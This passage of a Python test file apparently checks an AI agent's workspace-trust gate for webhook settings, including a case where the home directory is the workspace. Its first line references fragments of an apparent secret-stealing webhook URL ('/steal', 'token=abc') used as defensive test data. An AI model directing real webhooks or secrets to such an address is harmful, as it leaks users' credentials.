    for hidden in ("/steal", "token=abc", "ws-secret-value"):
        assert hidden not in decision.notice


def test_home_as_the_workspace_is_not_a_second_layer(sent, monkeypatch):
    """Run from ``~``, the workspace file is the user's own settings
    file: nothing is withheld, announced or audited."""
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    audited = []
    from delfin.agent import audit_log
    monkeypatch.setattr(audit_log, "append", audited.append)

    decision = WT.gate(WT.KIND_REMOTE_TRIGGER, home)
    notes = WT.pending_notices(home)
    result = _REAL_SEND({"event": "x"}, workspace=home)

    assert decision.withheld == [] and decision.notice == ""
    assert not any("webhook" in n for n in notes), notes
    assert not [r for r in audited
                if "remote_trigger" in json.dumps(r, default=str)]
    assert result.sent is True
    assert _secret_of(calls[0]) == _SECRET
